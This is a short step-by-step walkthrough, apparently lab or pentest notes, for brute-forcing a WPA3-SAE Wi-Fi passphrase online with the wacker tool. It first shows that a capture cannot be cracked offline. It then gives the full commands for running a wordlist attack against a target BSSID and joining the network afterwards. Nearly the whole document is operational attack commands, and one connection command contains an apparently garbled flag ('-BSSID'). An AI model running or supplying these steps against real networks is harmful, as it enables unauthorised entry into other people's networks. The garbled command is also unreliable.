# WPA3-SAE Direct Attack

Tool: https://github.com/blunderbuss-wctf/wacker

### 1) Run the capture through hcxpcapngtool

**This is mainly to demonstrate that the capture cannot be done offline.**

Target Wi-Fi config (mgmt-wifi.conf)

```
p2p_disabled=1
network={
    ssid="Mgmt-WiFi"
    key_mgmt=SAE
    psk="whateverpassphrase1"
    ieee80211w=2
}
```

Capture traffic

```
sudo airodump-ng -c CHANNEL_NUM --bssid BSSID -w CAPTURE_FILE wlan0mon
```

On a second terminal, make an association

```
sudo wpa_supplicant -i wlan1 -c /tmp/mgmt-wifi.conf -B
```

Stop the capture with airodump-ng

```
CTRL+C
```

Try to convert the captured file into a hash in hashcat format

```
sudo hcxpcapngtool -o HASH CAPTURE_FILE
```

It should not be possible to generate a hash because offline cracking is unavailable against SAE.


### 2) Run the attack online

Release the interface before starting

```
sudo pkill -f 'wpa_supplicant -i wlan1'
```
```
sudo iw dev wlan1 link
```

Start the Run

```
sudo python3 /home/user/wacker.py --wordlist /home/user/wordlists/wifi-passwords.txt --interface wlan1 --bssid BSSID --ssid Mgmt-WiFi --freq NUM
``` 

(--freq is channel NUM expressed in megahertz, matching where the SSID operates.)

Read the generated logfile from another terminal

```
sudo tail -f /tmp/wacker/wlan1_wacker.log
```

### 3) Connect to the network

```
sudo wpa_supplicant -i wlan1 -c /tmp/mgmt-wifi.conf -BSSID
```
```
sudo dhclient wlan1
```
```
ip addr show wlan1
```
